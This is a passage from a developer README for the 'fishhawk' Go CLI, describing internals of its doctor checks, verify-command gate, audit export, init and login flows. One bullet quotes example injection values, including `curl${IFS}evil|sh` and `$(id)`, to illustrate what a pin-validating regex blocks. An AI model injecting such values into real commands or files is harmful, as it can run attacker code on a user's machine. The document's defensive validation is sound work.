provider. Pinned by `TestRunnerStart_RoutesStageExecutorAgent`, `TestRunnerStart_UnsupportedExecutorAgent_RefusesBeforeSpawn`,
`TestRunnerStart_StageReadFails_RefusesSpawn`, `TestRunnerStart_StageNotInRun_RefusesSpawn` and
`TestRunnerStart_NonUUIDRunID_RefusesSpawn`.

**`run start` ladder difference (`--forge` on run-create).** `fishhawk run start --forge github|gitlab` is validated
locally (anything else is a usage error with no request) and sent as the optional `forge` field on `POST /v0/runs`,
where explicit always wins. Omitted, the behaviour depends on whether the CLI fetched the issue from github.com:
with `--issue` (or an `issue:N` trigger ref) and `--forge` omitted, the `gh issue view` fetch runs and the request
**pins `forge: github`** — on the ATTEMPT, not on gh success, so an absent gh or a transient gh error cannot mint two
otherwise-identical invocations under different forges; with neither, the request omits `forge` and the backend
derives it from the registered installation for the repo owner (default github). `--forge gitlab` with `--issue`
skips gh entirely (gh reads github.com only) and warns that the run proceeds without inline issue context.

## Campaign command internals (E25.9 / #1448)

`cmd/fishhawk/campaign.go` (`campaign start|status|list|resume`, documented above) is a thin terminal surface over the
E25.4 campaign REST endpoints — `POST /v0/campaigns`, `GET /v0/campaigns/{id}/status`, `GET /v0/campaigns`, and
`POST /v0/campaigns/{id}/resume` — via the typed `CreateCampaign`/`GetCampaignStatus`/`ListCampaigns`/`ResumeCampaign`
client methods in `internal/httpclient/`.

History: the campaign `operator_agent` override (E25.12 / #1451) was **deferred on the CLI** when E25.9 shipped —
wiring `campaign start --operator-agent '<json>'` required adding the field to `httpclient.CreateCampaignInput`
(`cli/internal/httpclient/httpclient.go`), which fell outside that slice's scope (its scope amendment was not granted
in time), so the MCP `fishhawk_start_campaign` tool carried the override first. The CLI flag has since landed as the
small typed-wrapper follow-up (see `campaign` above).

## Compliance-export internals (E9.4 / #1607)

`cmd/fishhawk/export.go::runExport` is the reference consumer of `GET /v0/audit/export`(`.csv`); the operator behavior
is documented under `export` above. Implementation notes:

- `paginate` follows the `X-Fishhawk-Export-Complete` / `X-Fishhawk-Export-Next-Cursor` header continuation
  automatically, assembling ONE complete bounded file.
- `assembleJSONExport` keeps each `runs` value + `schema`/`exported_at` as `json.RawMessage`, so run subtrees are
  byte-preserved and the assembled body is exactly the three-field Export v1 shape the verifier's
  `DisallowUnknownFields` `ParseExport` accepts. It unions the per-page `runs` maps (disjoint — the global partition
  is first-page-only), erroring on a duplicate run key or a complete=false page with no cursor.
- `assembleCSVExport` concatenates pages keeping only page 1's header row, erroring on a header mismatch.
- `writeExportOutput` writes `--out` atomically (temp file + rename).
- Client methods `ExportAudit`/`ExportAuditCSV`/`exportRaw` in `cli/internal/httpclient/httpclient.go` return the raw
  body + parsed continuation headers.
- The pgtest-backed cross-module round-trip through the built `fishhawk-verify` binary (seed → export → verify exit 0;
  tamper → exit 1 `hash_mismatch`) lives in `backend/internal/server/audit_export_roundtrip_test.go`.

## Onboarding preflight internals (E29.5; `--spec-only` E36.1 / #1639)

`cmd/fishhawk/doctor_onboarding.go` extends `fishhawk doctor` (`doctor.go`) into the per-repo onboarding preflight
documented above. Implementation notes:

- `checkOnboardingReadiness(backendURL, token, repo)` calls the E29.4 endpoint
  (`GET /v0/onboarding/readiness?repo=owner/name`, served by `backend/internal/server/onboarding.go`) ONCE via the
  `doctorHTTPDo` seam and expands its payload into one `checkResult` per precondition: **app installed** (fail +
  install-URL remediation when not installed), **reviewer available: `<provider>`** per declared reviewer (fail
  carrying the adapter `missing_hint` — or, when the model was authoritatively rejected, the `model_hint`
  did-you-mean; and since #3578 a **warn** when the resolved model is `unverifiable` or `priced:false`, the
  `model_hint` riding along as the remediation and the detail marked `(unverified)` / `(unpriced)`; a legacy
  backend serving none of these fields still renders `ok`), **token scope adequate** (fail listing `scopes.missing` + a
  `fishhawkd token issue` reissue hint), and **workflow spec (committed) valid** (fail with the server parse/validate
  error + a `fishhawk validate` hint when `source==fetched && !valid`; warn when `source==unavailable`).
- `workItemProviderRung(*workItemProviderReadiness)` (#3646) renders the **work-item provider registered** rung from
  the `work_item_provider` key, and is the ONLY onboarding rung added since #3161 that can report `fail`. Four states:
  `nil` (an older fishhawkd served no key) draws NO rung — absence is "cannot answer", not `unregistered`, and the
  pointer matters more here than on the other rungs precisely because a zero-valued decode would FAIL the command on a
  backend that made no claim; `registered` is `ok` naming the resolved provider; `unregistered` is **fail**, the detail
  naming the provider, the registered set (or "no work-item provider is registered at all" on an empty one) and the
  501 consequence, with the server's `missing_hint` carried verbatim as the remediation and a local fallback naming the
  startup-registration contract when it is empty; `unknown` — and ANY status this build does not recognise — is `warn`,
  never a pass, with the non-claim ("this is NOT evidence that the provider is unregistered") appended to the
  remediation. Pinned by `TestDoctorOnboarding_WorkItemProvider*` in `doctor_onboarding_test.go`, including
  `_MovesTheAggregate` — the counterpart of `_ReviewGroundingOff_DoesNotMoveTheAggregate`: where that rung must never
  move the doctor's fail/warn tally, this one must. Long-form contract:
  `backend/internal/server/README.md` § "Work-item provider rung".
- Any transport error / non-200 / unresolved repo degrades to a single WARN — never a crash.
- It ALSO returns a `readinessOutcome` (#2480) whose `answered` is true ONLY on HTTP 200 AND a decodable body — a
  malformed 200 leaves `answered` false. `runDoctor` resolves the bearer credential ONCE (`resolveDoctorCredential`,
  the same `newClient` ladder: `--token`/`$FISHHAWK_TOKEN` > `credstore.Load` via the `doctorCredLoad` seam, then a
  proactive refresh via `doctorCredRefresh` when `credstore.NeedsRefresh` says so — a failed refresh or an
  unrefreshable expired credential is carried as `resolveErr` onto the token rung, visible, never "no credential"), probes
  readiness FIRST with it, then threads the outcome into `checkToken`: the token rung no longer gates on the `fhk_`
  prefix (the prefix only labels the class), warns when no credential resolved, and — when readiness `answered` — a
  `/v0/runs` 401/403 degrades to warn instead of fail, so a server-authenticated OAuth/cookie identity is not blocked
  by the local heuristic. `token scope adequate` stays the authority on scope. The readiness rungs are appended LAST so
  the printed rung ORDER is unchanged.
- `checkMCPRegistration(backendURL)` parses `claude mcp list` (`matchMCPRegistration`: first-`: ` split, trailing
  ` - <status>` and ` (HTTP)`/` (SSE)` markers stripped) and matches a `fishhawk`/`fishhawk-*` name OR an http(s)
  target whose host:port equals the backend's with a `/mcp` path; a `claude mcp get` fallback probes BOTH the stdio
  `fishhawk` and HTTP `fishhawk-http` names when `list` errors; an unavailable `claude` CLI degrades to warn, never a
  false ok or fail.
- `resolveRunnerBinary` gained a `fishhawk-runner` sibling-of-executable tier (via the `doctorExecutable` seam)
  mirroring the MCP dispatch path, and `checkRunnerBinary` warns (not fails) when every tier misses — the CLI cannot
  observe the serving binary's sibling dir. `checkBackendSHADrift` skips outright (`isBackendSourceCheckout`: a
  `backend/cmd/fishhawkd` dir + a root `go.work`) when the working dir is not the backend's own source checkout.
- `checkExecutionPath(workingDir)` is the client-side complement: it resolves same-document reuse via
  `spec.ResolveReuse` (so it decodes the SAME document the validator sees, #2340) and then a shallow `yaml.v3` parse
  of the resolved bytes reports ok only when EVERY stage declares a non-empty executor (agent, human, or delegate)
  and FAILs naming the unconfigured stage(s) — a mixed workflow (some stages configured, at least one not) is flagged
  (an E29.5 approval condition). A v2 stage inheriting its executor from a `defaults` block or an `extends` base
  therefore counts as configured; an unresolvable spec degrades to warn pointing at `fishhawk validate` (`checkSpec`
  stays the authority on a broken or schema-invalid spec).
- The `--repo` flag targets the readiness probe, auto-detected from git origin via `detectGitHubRepo` when unset.
- No backend changes were needed: E29.4 ships every server-side probe.
- `--spec-only` (E36.1 / #1639) restricts the run to the three environment-free rungs — `checkSpec` (schema validity) +
  `checkCharter` (E74.3 / #3718: the charter document parses to at least one rubric id under `scaffold.RubricRowPattern`,
  the grooming reader's row shape; absent → warn, empty/rubric-less/escaping `charter.path` → fail) +
  `checkExecutionPath` (per-stage executor coverage) — and skips every docker/backend/token/MCP/git/gh/host-environment/onboarding rung.
  `checkVerifyCommand` is deliberately NOT in that set: it provisions a git worktree and spawns a subprocess, so it is
  neither environment-free nor byte-only.

## Verify-command rung internals (E48.58 / #2485)

`cmd/fishhawk/doctor_verify.go` is the `verify command` rung. Four pieces:

- `collectVerifyCommands(workingDir)` reads the RESOLVED document (`spec.ResolveReuse` before the shallow `yaml.v3`
  decode, for the same reason `checkExecutionPath` does — #2340: a workflow-v2 stage may inherit its whole executor,
  verify block included, from a `defaults` block or an `extends` base) and returns the DISTINCT non-empty
  `executor.verify.command` values in a deterministic (sorted workflow name, then stage) order, plus a
  `verifySpecState` distinguishing no-spec / read-error / resolve-error / parse-error / no-verify-block /
  empty-command from the runnable case. Each state maps to exactly one warn branch.
- `provisionDoctorWorktree(ctx, workingDir)` resolves the shared gitdir with
  `git rev-parse --path-format=absolute --git-common-dir` — **the `--path-format=absolute` is load-bearing**: a bare
  `--git-common-dir` returns the RELATIVE `.git` even under `-C <dir>`, which resolved against the doctor process's
  cwd would provision the worktree, and point `cmd.Dir`, at the wrong checkout entirely. It pins HEAD once and runs
  `git worktree add --detach <common>/fishhawk-worktrees/doctor-verify-<pid> <pinned sha>`. The returned cleanup runs
  on every exit path (pass, fail, timeout), never depends on the caller's possibly-cancelled context, and is safe to
  call twice. A leftover from a SIGKILLed doctor is reclaimed best-effort by a targeted `worktree remove --force --force`
  of its own path, never by an `os.RemoveAll` of a directory the rung did not create, and never by a repo-wide
  `git worktree prune`, which would deregister any worktree invisible to the doctor process (#4281). Provisioning runs under a DEADLINE (E48.73 / #2505):
  `verifyProvisionTimeout(effective)` = the effective per-command cap (`--verify-timeout` min'd against the spec's
  `executor.verify.timeout`, resolved once by `effectiveVerifyTimeout` and shared with the child) plus a fixed
  `verifyProvisionHeadroom` (30s) of checkout allowance — derived from the operator's cap because that is where they
  already expressed their patience, and ADDITIVE rather than a share of it so a slow checkout can never silently
  shorten the command's own run and misreport a healthy command as a timeout fail. The budget is PER CANDIDATE (a slow
  first checkout must not shrink the second's, the same reason each candidate gets its own worktree) and is cancelled
  the instant provisioning returns, so it can never reach the verify child — `runVerifyCandidate` gets a fresh
  background context and derives its own deadline. A provisioning failure is still a **warn**, but one caused by that
  budget gets its own remediation naming the exceeded budget, that the CHECKOUT (not the verify command) ran long, and
  `--verify-timeout` as the knob that raises it. The three provisioning git invocations go through the
  `doctorVerifyGitRun` package-var seam (the `doctorLookPath` / `doctorRunOutput` style) for exactly the deadline test
  #2505 asks for — a fake can observe the context each call receives without wedging real git. The cleanup closure is
  deliberately NOT behind that seam and keeps its own `context.Background()` + `verifyCleanupTimeout`: cleanup must
  survive the caller's cancellation and is already bounded, so a fake observes provisioning traffic only. That
  asymmetry is intentional — "are all git calls injectable" is correctly answered no.
- `runVerifyInWorktree` mirrors the runner's `runBoundedGateCommand` containment shape: a bounded child context,
  `SysProcAttr{Setpgid: true}`, and a `cmd.Cancel` that SIGKILLs the whole process GROUP — SIGKILL to the direct child
  alone leaves grandchildren holding the inherited stdout pipe and `CombinedOutput` then blocks past the deadline.
  It also assigns `cmd.Env = sanitizedVerifyEnv()`, mirroring `runner/cmd/fishhawk-runner/gateenv.go`'s default-deny
  allow-list (ADR-029 / #650 item 4) so the spec-supplied child never inherits the doctor process's credentials; the
  two copies are duplicated rather than shared because `cli` and `runner` are separate modules and the runner's lives
  in package `main`. A timeout is classified only when `cmdErr != nil`, so a command that exits 0 as the deadline
  fires is not misreported as a timeout fail.
- `checkVerifyCommand` composes them. Per the #2485 approval condition it runs EVERY distinct command with the
  timeout cap applied PER COMMAND, is ok only when all pass, and on any non-zero exit or timeout FAILs naming which
  command (and which stage) failed.
- `checkVerifyCommandGated` is the DEFAULT-DENY gate in front of it and the only thing `doctor.go` calls. Execution
  requires `--run-verify-command`; `--skip-verify-command` wins over it. The gate exists because this is the one rung
  that executes a string supplied by the checkout under inspection, and `doctor` is what an operator runs FIRST — on a
  repository they may have cloned and not yet read. `sanitizeVerifyEnv` bounds what that child can steal but nothing in
  the CLI bounds what it can send, and the operator's machine is a higher-value execution context than the runner's,
  so under Fishhawk's lethal-trifecta and uncontrolled-egress threat model the default is not to run it. Both
  non-executing paths are a warn naming the flag that changes the outcome, so the rung stays visible on every run.

Operator guide: `docs/onboarding.md`.

## Host-environment rungs (E83.55 / #4088)

`cmd/fishhawk/doctor_env.go` adds six rungs to the non-`--spec-only` list, after `CLI version` and before the
onboarding readiness rungs. Five are causes of a red verify the diff did not introduce; the sixth, `local CA trust`, is
the cause of an MCP client that fails TLS while already authenticated. **None returns `fail`** — they
are dev-host heuristics, not preconditions — and a rung that does not apply returns `ok` with a `skipped — ` detail
(the `backend SHA drift` convention). No flag was added, so `internal/cmdinfo` and the generated site CLI reference are
unchanged.

- **Which root each rung uses.** `checkout location`, `golangci-lint pin` and `go toolchain pin` resolve the checkout
  with `doctorCheckoutRoot`: git's authoritative `git rev-parse --show-toplevel`, falling back to the absolute
  `--working-dir` when git cannot answer, symlinks resolved. `checkout location` also uses `doctorGitCommonDir`
  (`git rev-parse --path-format=absolute --git-common-dir`, symlinks resolved; empty when git names no existing
  absolute directory). They deliberately do NOT use `resolveRepoRoot` (the walk-up to the first `.git` entry that
  `charter document` and `init` use): only git resolves a linked worktree to both its toplevel and the shared common
  dir its `.git` FILE points at, and the walk-up silently returns the working dir unchanged outside a repository.
  `host load` and `orphaned shells` read no root — they inspect the host, and `local CA trust` reads only
  `--backend-url` and doctor's own environment.
- **`checkout location`** (macOS only; any other GOOS is skipped before anything is exec'd). Three independent signals,
  any one warns: (a) **synced path** — the root is inside `~/Documents` or `~/Desktop` AND iCloud Desktop & Documents
  sync is detected for that folder, i.e. `~/Library/Mobile Documents/com~apple~CloudDocs/<Documents|Desktop>` resolves
  (EvalSymlinks) to the same real path as the home folder. That marker is observed on the operator host, not
  documented by Apple; under the folder with no marker is NOT a signal (the `ok` detail says sync was not detected),
  and the marker is only consulted when the root is already under one of the two folders. (b) **conflict copies** — a
  name matching `^(.+) [0-9]+(\.[A-Za-z0-9]+)?$` is flagged ONLY when its de-suffixed original (stem + extension) is a
  sibling in the same directory, so a tracked `Chapter 2.md` is not flagged unless `Chapter.md` exists. Scanned: the
  checkout top level, the common dir top level, `<common>/objects/pack` (top level), and `<common>/refs/` recursively
  (never through a symlinked directory), under one shared budget of 20000 entries (`doctorConflictScanLimit`; a
  truncated scan is noted in the detail). (c) **dataless files** — macOS `find -flags +dataless -type f` over the
  checkout (pruning `.git` and `node_modules`) and over `<common>/objects/pack` (`-maxdepth 1`), 30s each; output is
  used even when `find` exits non-zero, and an empty output with an error is reported as "could not check", never as
  a signal. The remedy: move the checkout out of the synced folder (e.g. `~/Projects/<repo>`) after hydrating it
  (`find . -flags +dataless -type f -print0 | xargs -0 cat >/dev/null`) and `git worktree repair`, or turn off the sync;
  diff each `* N` copy against its original before removing it.
- **`golangci-lint pin`.** The pin is the first non-comment `ARG GOLANGCI_LINT_VERSION=<v>` of
  `deploy/gate-image/Dockerfile` (quotes stripped — the `scripts/check-gate-image` `arg_default` parse, which holds that
  ARG equal to every CI pin site). No file or no ARG skips the rung (an external repo has no pin site), and so does a
  pin that is not `vX.Y[.Z]` (`skipped — golangci-lint pin unparseable`): the checkout is untrusted input and the pin is
  formatted into a copy-pasteable command, so `dockerfilePinRe` keeps a value like `v2.8.0;curl${IFS}evil|sh` or
  `1.25.6$(id)` out of the `hint:` line. `golangci-lint
  version` runs in the root (10s); not on PATH, unparseable output (`has version v?X.Y.Z`), or a version differing from
  the pin warns, naming the pinned `install.sh` command and `scripts/test lint --in-gate-image`.
- **`go toolchain pin`.** The pin is the column-0 `go X.Y[.Z]` directive of `<root>/go.work`, else `<root>/go.mod`
  (neither: skipped). `go version` runs in the root (30s) so the operator's `GOTOOLCHAIN` and the workspace's toolchain
  selection apply; MAJOR.MINOR is compared. Newer warns with `go env -w GOTOOLCHAIN=go<toolchain>` (the AGENTS.md #3237
  trap) plus `scripts/test lint --in-gate-image` when the gate image exists; older warns to upgrade or unset
  `GOTOOLCHAIN=local`. `<toolchain>` is the Dockerfile's `ARG GO_VERSION` when present and `X.Y[.Z]`-shaped (a `go` prefix
  trimmed; any other value is never rendered, for the same reason), else the directive with `.0`
  appended when it has no patch (`go 1.25` → `go1.25.0`).
- **`host load`.** The 1-minute load average from `/proc/loadavg`, else `sysctl -n vm.loadavg`, else `uptime` — the
  `runner/internal/hostload` ladder, duplicated because the cli module cannot import `runner/internal`. It warns when
  load exceeds `doctorHostLoadFactor` (4.0) × cores, the runner's #3663 `host_overloaded` factor, naming the top 3 CPU
  consumers from `ps -axo pid=,pcpu=,comm=` (sorted in Go; best-effort). A core count ≤ 0 decides nothing.
  `TestDoctorHostLoadFactor_MatchesRunnerHostload` reads `runner/internal/hostload/hostload.go` (anchored on
  `pkgSrcDir`, never `runtime.Caller`) and fails closed when it is unreadable or no longer declares
  `DefaultFactor = 4.0`, so the two factors cannot drift silently.
- **`orphaned shells`.** From `ps -axo pid=,ppid=,pcpu=,etime=,comm=`: a process whose comm basename (leading `-`
  stripped) is `sh`/`bash`/`zsh`/`dash`/`ksh`, whose parent is pid 1, at ≥ 50% CPU and ≥ 5 minutes elapsed
  (`[[dd-]hh:]mm:ss`). Such a shell sits outside every run's process tree, so the runner's stage-exit sweep cannot
  reach it. The remedy names `pgrep -fl 'fishhawk-runner --run-id'` and `kill <pids>`. This is a **macOS dev-host
  heuristic**, and both the `ok` and the `warn` detail say so: under a subreaper (`systemd --user`, tmux) orphans
  re-parent there and are missed, and inside a container (pid 1 = the entrypoint) long-running shells it started are
  reported — so `none` is not proof.
- **`local CA trust`** (#5227). Keyed on `--backend-url` through `localCATrust`, the helper the `MCP registered`
  rung also applies to a matched https loopback registration URL. Plain http is skipped, and so is https on a
  non-loopback host (a publicly-trusted certificate needs no local CA). https on `localhost`, `127.0.0.0/8` or `::1`
  warns when `NODE_EXTRA_CA_CERTS` is unset, names a path that does not exist, or names something that is not a regular
  file; a usable path is `ok` and named (a CA path is not a secret). The hint names the symptom, `unable to verify the
  first certificate` while already authenticated, says the stored Fishhawk token is shared across repositories on one
  host while each project's MCP registration and launch environment are separate, gives
  `export NODE_EXTRA_CA_CERTS=<fishhawk checkout>/.fishhawk/cache/tls/ca.pem` before launching `claude`, and points to
  `docs/local-tls.md` § "Second repository on the same host". It reads doctor's OWN environment, which can differ from
  the one `claude` is launched with — a heuristic, hence warn-only.
- **Seams.** `doctorEnvRunOutput(timeout, dir, name, args...)` (stdout AND error, so a non-zero `find` still yields its
  output; a missing binary satisfies `errors.Is(err, exec.ErrNotFound)`), `doctorReadFile`, `doctorUserHomeDir`,
  `doctorGOOS`, `doctorNumCPU` — package vars in the `doctorRunOutput` style, so every branch is unit-tested on any
  host (`doctor_env_test.go`).

## Init internals (E29.3)

`cmd/fishhawk/init.go::runInit` implements the `fishhawk init` behavior documented above. Implementation notes:

- Resolves the repo root by walking up from `--working-dir` to the `.git` boundary (`resolveRepoRoot`, mirroring
  `spec_discover.go`; falls back to the working dir when no `.git`).
- Writes `<root>/.fishhawk/workflows.yaml` via the E29.1 `spec.Generate` (`cli/internal/spec`), which validates its
  own output and fails closed on an invalid delta.
- An existing spec is reported `skipped-existing` and init exits 0 (the #3718 relaxation, so a re-run is uniformly
  idempotent); `--force` regenerates the spec only (`writeInitSpec`).
- `resolveForgeTarget` derives the work-management provider from `gitRemoteOriginURL`: `parseGitHubRemote` →
  `github_projects` + owner; `parseGitLabRemote` (a host containing `gitlab`, in an origin that parses cleanly) or `--gitlab-project` → `gitlab`; an
  absent/unrecognised origin degrades to `github_projects` with a fill-me-in owner and prints a `forge:` line saying so.
- `scaffold.EnsureFiles` (E74.3, `cli/internal/scaffold`) writes `.fishhawk/charter.md` (skeleton),
  `.fishhawk/operator.yaml` and `.fishhawk/work-management.yaml` only when absent (`O_EXCL`), one
  `<path> created|skipped-existing` line each. The render runs first through the `initScaffoldFiles` seam, so an
  invalid render fails init with nothing written. Details: `internal/scaffold/README.md`.
- `bridge.EnsureAgentDocs` (E29.2, `cli/internal/bridge`) ensures the AGENTS.md managed block + the CLAUDE.md
  `@AGENTS.md` import — idempotent, with per-file status reported.
- `registerMCP` (`mcpregister.go`) registers `fishhawk-http` at `<--backend-url>/mcp` over the `doctorRunOutput`
  seam: skip flag → print; `claude` absent and `codex` and/or `agy` present → print `codex mcp add fishhawk-http --url …`
  and/or `agy mcp add --type http fishhawk-http …`; none → print the Claude Code command; cwd ≠ repo root → print
  `cd <root> && …`; `claude` present at the root + already registered (`matchMCPRegistration` / `mcpGetFallback`) →
  no add; else `claude mcp add --transport http` (a non-zero exit is a warning). It never fails init. **The cwd check
  precedes the already-registered probes** because Claude
  Code's default scope is cwd-keyed, so `claude mcp list` answers for the CURRENT directory: a match seen from
  somewhere else would report the TARGET repository as registered without anything about the target having been
  inspected. Every interpolated word goes through `shellQuote`, so a root or backend URL holding a space or a shell
  metacharacter is printed as ONE literal argument rather than split or executed when the line is pasted.
- The printed checklist is local-path first (`fishhawkd`, token, App install on GitHub targets, `fishhawk run start
  --runner-kind local` + `fishhawk runner start`) with GitHub Actions as the labelled alternative, marked not usable yet; the App-install URL
  (`https://github.com/apps/fishhawk/installations/new`) is the same URL `doctor_onboarding.go` emits.
- Closes by calling `runDoctor` with the equivalent flags (soft — a doctor failure is reported but does not fail
  `init`, because the scaffold succeeded).
- No schema/API/state changes; the one behavioural relaxation is the existing-spec re-run above.

## Global flags

| Flag | Env | Default |
|---|---|---|
| `--backend-url` | `FISHHAWK_BACKEND_URL` | `http://localhost:8080` |
| `--token` | `FISHHAWK_TOKEN` | `""` (dev backends with stubbed auth) |
| `--timeout` | — | `10s` for the root overview, `60s` for named commands using the common flags |

`--token` will become required once auth is enforced everywhere; for now most dev backends accept anonymous calls via the `authStub` middleware. When `--token` / `FISHHAWK_TOKEN` is empty, the overview and subcommands fall back to an ordinary credential minted by `fishhawk token login` (keyed by `--backend-url`); an explicit flag/env token always wins over the stored one.

Device login accepts `--adr-ratify` (off by default), `--provider` (`github` by default, or `gitlab`) and `--client-id` / `FISHHAWK_OAUTH_CLIENT_ID`. The client ID defaults to the deployment's advertised device client. A token issued to another client fails with `401 token_verification_failed` (#4627). Browser login with `--oauth` refuses all three explicit device flags and reads `--oauth-client-id` instead (default `fishhawk-cli`, registered with `fishhawkd oauth client register`).

**Enable Device Flow (setup, GitHub).** The OAuth App backing `FISHHAWK_OAUTH_CLIENT_ID` must have GitHub's per-app **Enable Device Flow** checkbox turned on (GitHub → Settings → Developer settings → the App → check **Enable Device Flow** → Update application). Until it is, GitHub answers the device-code request with `device_flow_disabled` — in either a non-2xx error body or a 200 response with no `device_code` — and `token login` now appends an actionable hint naming the exact checkbox location on top of GitHub's error text, rather than surfacing `error_description` verbatim (#1752).

**Two GitLab applications (setup, GitLab).** A GitLab-configured backend registers **two** applications, because one cannot serve both legs: a **Confidential** one for browser sign-in (`FISHHAWKD_GITLAB_OAUTH_CLIENT_ID`/`_SECRET`/`_CALLBACK_URL`, whose code exchange sends a `client_secret`) and a **NON-Confidential** one for the device flow (`FISHHAWKD_GITLAB_DEVICE_CLIENT_ID`, which posts `client_id` only per RFC 8628 §3.4). There is deliberately no fallback between them. `token login --provider gitlab` drives the device application; the id it uses is whatever the backend advertises for the gitlab entry.

## Install

    go install github.com/kuhlman-labs/fishhawk/cli/cmd/fishhawk@latest

Standalone installation requires a published `credstore` pin with the APIs used by the CLI, including `StoreRatification` and `RatificationPath`.

`cli/go.mod` carries NO `replace` directive — `go install` refuses a module with one ([go.dev/ref/mod#go-install](https://go.dev/ref/mod#go-install)) — and requires the sibling `credstore` module by **pseudo-version** instead (#4117). `cmd/fishhawk/gomod_test.go`'s `TestCLIModuleIsGoInstallable` pins that precondition: no `replace` (single-line or block), a pseudo-version credstore require, and both `go.sum` hashes for exactly that version. A plain `go build` cannot catch a regression there, because workspace mode ignores both.

A `go install`ed CLI is **unstamped**, so `fishhawk version` falls back to the module version Go recorded in the binary (a pseudo-version for `@latest` or a commit, the tag for a tagged ref) with no git SHA, because module-cache builds carry no VCS settings (#4139). A plain `go build` from a git clone prints `dev (<commit>)`, with `-dirty` appended when the tree is modified. An ldflags stamp always wins over the fallback. Stamped builds come from `scripts/release-ldflags` (see `scripts/README.md` § "Release stamping").

**Workspace precedence.** Inside the repo, `go.work`'s `use ./credstore` wins over the pin, so local, CI and gate builds always compile the in-tree credstore; the pin only governs `go install` and `GOWORK=off` builds.

**Bumping the pin (upkeep contract).** After a credstore change the CLI consumes MERGES to `main`, bump the pin to the merged commit:

    cd cli && GOWORK=off go get github.com/kuhlman-labs/fishhawk/credstore@<merged-sha> && GOWORK=off go mod tidy

and commit `cli/go.mod` + `cli/go.sum` together. Run `TestCLIModuleIsGoInstallable` and build from `cli/` with `GOWORK=off go build ./cmd/fishhawk`. Verify isolated installs at the published pin-update revision and at `@latest` after publication. Until then a `go install` at a later commit builds against the OLD credstore: a missing API fails to compile (loud), but a behaviour-only credstore change is silent. The bump needs network (the module proxy resolves the pseudo-version); never run `go mod tidy` with `GOPROXY=off`.

## Build and test

From the repo root (workspace-aware):

    go build ./cli/...
    go test -race ./cli/...

Or from this directory directly:

    go build ./...
    go test ./...

`cmd/fishhawk`'s tests push into `t.TempDir()` bare origins (`autopr_test.go`), so this package carries the same git auto-maintenance pin as `runner/cmd/fishhawk-runner` (#3503, extended here by #3507): `cmd/fishhawk/gitmaint_test.go` adds a `TestMain` that writes a one-key `[maintenance]\n\tauto = false\n` gitconfig into its own temp dir and exports `GIT_CONFIG_GLOBAL` at it before `m.Run()`, plus a `TestHarnessDisablesAutoMaintenanceOnLocalPush` that pushes a real commit into a real bare origin under `GIT_TRACE2_EVENT` and fails if the trace shows a spawned `maintenance` child. Deleting the `TestMain` `os.Setenv` line turns it RED under `GIT_CONFIG_GLOBAL=/dev/null go test -run TestHarnessDisablesAutoMaintenanceOnLocalPush ./cmd/fishhawk/...` (the `scripts/test` posture). No test in this package overrides `GIT_CONFIG_GLOBAL` per-test, so — unlike `runner/internal/gitops` — there is no per-test coupling to repoint.

## Local invocation

    # Start a run
    fishhawk run start \
      --backend-url http://localhost:8080 \
      --repo kuhlman-labs/fishhawk \
      --workflow feature_change \
      --workflow-sha $(git rev-parse HEAD)

    # Watch its state
    fishhawk run status <run-id>

    # Pipe a machine-readable Run into jq (handy for demo / status loops)
    fishhawk run status <run-id> --output json | jq .state

    # List recent runs
    fishhawk run list --state running --limit 25

    # Mint a user-bound token via the OAuth device flow, then reuse it
    # implicitly (stored per backend URL; no --token needed afterwards).
    # login prints the user_code + verification_uri to stderr and polls
    # until you authorize in the browser:
    $ fishhawk token login --backend-url http://localhost:8080
    To authorize, visit https://github.com/login/device
    and enter code: WDJB-MJHT
    Waiting for authorization…
    Logged in as github:octocat (scope: operator). Token stored for
    http://localhost:8080. (v0 tokens do not expire.)

    # The OAuth 2.1 login against the backend's own authorization server
    # (one-time `fishhawkd oauth client register` first — see above). The
    # URL is always printed; the browser is opened when one is available:
    $ fishhawk token login --backend-url http://localhost:8080 --oauth
    To authorize, open this URL in your browser:
      http://localhost:8080/v0/oauth/authorize?client_id=fishhawk-cli&code_challenge=…&redirect_uri=http%3A%2F%2F127.0.0.1%3A51000%2Fcallback&…
    Waiting for the authorization callback on http://127.0.0.1:51000/callback ...
    Logged in to http://localhost:8080
    client:  fishhawk-cli
    scope:   read:runs write:approvals …
    expiry:  2026-09-07T12:15:00Z (refreshed automatically)
    stored:  ~/.config/fishhawk/credentials

    # Same flow against a GitLab-configured backend — the instance base
    # URL and the device client_id both come from backend discovery:
    $ fishhawk token login --backend-url http://localhost:8080 --provider gitlab
    To authorize, open https://gitlab.example.com/oauth/device
    and enter code: GLAB-5678
    Waiting for authorization…
    Logged in to http://localhost:8080
    subject: gitlab:alice

    # token list shows the ordinary stored credential — subject / scope / provider /
    # expiry — without contacting the backend or printing the secret:
    $ fishhawk token list
    http://localhost:8080
      subject:  github:octocat
      scope:    operator
      provider: github
      expiry:   none (v0)

    # Approve the plan stage on a run from the terminal (ADR-019 / #320)
    fishhawk plan approve <run-id> --reason "scope looks right"

    # Reject — recording a reason is encouraged but not required
    fishhawk plan reject <run-id> --reason "scope too wide; split the migration"

    # Inspect the audit log without leaving the terminal
    fishhawk audit list <run-id>
    fishhawk audit list <run-id> --category approval_submitted --output json | jq .

    # Follow a run's audit log in a side terminal
    fishhawk audit tail <run-id> --interval 1s

## Documentation generator (E12.4 / #2264)

The four **Reference** pages of the documentation site — the workflow spec, the
plan schema, the CLI, and the REST API — are generated from the canonical
sources rather than hand-written, so they cannot drift from what they document:

- `internal/cmdinfo` is the importable inventory of the CLI surface: the root overview and every leaf
  command, its synopsis, argument summary, and the exact set of flag names it
  registers. Both `cmd/fishhawk`'s `printUsage` and the docs generator render
  from it. It is hand-maintained but bound to the binary — the package-main test
  `TestCLIFlagsMatchExecutableSurface` drives each command in-process with `-h`,
  harvests the live flag set the `flag` package renders (a `flag.VisitAll` walk),
  and asserts SET EQUALITY against `cmdinfo` in BOTH directions. A flag added to
  a command without updating `cmdinfo`, or a stale `cmdinfo` flag, reddens it.
  `TestCustomUsageCommandsArePinned` closes the vacuity hole where a command that
  overrides `fs.Usage` without calling `fs.PrintDefaults()` would harvest empty.
- `internal/docgen` renders each page: `jsonschema.go` walks a JSON Schema
  (parsed as YAML so field order is preserved) into field tables with exhaustive,
  by-JSON-pointer accounting; `openapi.go` renders the API per `(method, path)`
  operation; `cli_page.go` renders from `cmdinfo`; `spec_pages.go` adds the
  major-to-major shape deltas and the §4-primitive demonstration; `docgen.go`
  splices each rendering between the page's `<!-- BEGIN/END GENERATED -->`
  markers, failing closed on a missing, duplicated or inverted marker pair.
- `cmd/fishhawk-docgen` is the entry point (`--check` reports drift without
  writing). Regenerate with `scripts/gen-site-reference`. The gates are the Go
